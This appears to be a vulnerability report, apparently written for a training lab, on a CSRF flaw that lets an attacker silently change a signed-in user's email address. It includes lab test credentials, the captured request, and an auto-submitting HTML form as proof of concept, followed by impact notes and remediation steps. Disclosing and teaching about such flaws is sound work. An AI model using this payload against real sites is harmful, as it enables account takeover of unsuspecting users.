## Title
CSRF Email Hijack - Silent Account Takeover
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://preferences.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
The account settings page at `https://preferences.pwnedbox.site/index.php?action=settings` is vulnerable to Cross-Site Request Forgery (CSRF) when updating an account’s email address. The email update request accepts a `new_email` parameter without a CSRF token. An attacker can create a page that submits this request from a victim’s browser. If the victim is signed in and the browser sends the session cookie with the request, the application may update the account email without the victim intentionally making the change.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit the lab at `https://preferences.pwnedbox.site/index.php`.
2. Sign in using the provided test account:
   - Email: `carlos@neobank.io`
   - Password: `carlos@123`
3. Open **Settings** and note that the current email address is `carlos@neobank.io`.
4. Enter `satya@gmail.com` in the **New Email Address** field and capture the update request in Burp Suite. The request is a POST to `/index.php?action=settings` with the body:

   ```text
   new_email=satya%40gmail.com
   ```

5. Generate a CSRF proof of concept from the captured request. The following form submits the same email update automatically:

   ```html
   <html>
   <body>
     <form action="https://preferences.pwnedbox.site/index.php?action=settings" method="POST">
       <input type="hidden" name="new_email" value="satya@gmail.com">
       <input type="submit" value="Submit request">
     </form>
     <script>
       document.forms[0].submit();
     </script>
   </body>
   </html>
   ```

6. While still signed in, use Burp Suite’s **Test in browser** option to open the generated proof of concept in the authenticated browser.
7. Observe the success message and confirm that the current email address has changed to `satya@gmail.com`.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. Sign-in page showing the Carlos test account.

<img width="1920" height="970" alt="1" src="https://github.com/user-attachments/assets/15ff78ca-6a09-4a14-afd8-977a204ba5f1" />

2. Account settings showing the original email and the new email entered for the update.

<img width="1920" height="968" alt="2" src="https://github.com/user-attachments/assets/0a3d75e5-fad7-4d6a-869e-9f61c5423ae2" />

3. Captured POST request and the generated CSRF form in Burp Suite.

<img width="1916" height="1021" alt="3" src="https://github.com/user-attachments/assets/af1a362e-b83d-4e2b-a07e-050d0fb0848e" />

4. Successful update message and the changed current email address.

<img width="1920" height="972" alt="4" src="https://github.com/user-attachments/assets/bea0dddf-8ca6-45e5-ab8d-0a8b757716c2" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker could cause a signed-in user’s account email address to be changed without their consent. This can redirect account communications to an address chosen by the attacker and prevent the user from receiving messages at their original address.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Require a unique, session-bound CSRF token for email update requests and validate it on the server.
2. Validate the `Origin` or `Referer` header as an additional defense against cross-origin submissions.
3. Set session cookies with appropriate `SameSite`, `Secure`, and `HttpOnly` attributes.
4. Require recent authentication before changing an account email address.
